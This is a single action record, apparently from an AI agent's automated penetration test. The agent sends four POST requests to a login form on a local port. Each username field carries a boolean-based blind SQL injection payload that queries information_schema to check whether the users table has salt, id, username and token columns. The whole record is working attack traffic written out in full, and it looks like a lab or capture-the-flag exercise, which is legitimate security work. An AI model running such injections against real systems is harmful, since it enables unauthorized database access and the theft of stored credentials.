# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"col_salt","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users' AND column_name='salt')=1 -- -"},"max-body-size":128,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"是否存在 salt 列","tool_name":"do_http_request"},{"identifier":"col_id","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users' AND column_name='id')=1 -- -"},"max-body-size":128,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"是否存在 id 列","tool_name":"do_http_request"},{"identifier":"col_username","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users' AND column_name='username')=1 -- -"},"max-body-size":128,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"是否存在 username 列","tool_name":"do_http_request"},{"identifier":"col_token","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users' AND column_name='token')=1 -- -"},"max-body-size":128,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"是否存在 token 列","tool_name":"do_http_request"}],"identifier":"check_users_schema_columns"}
```

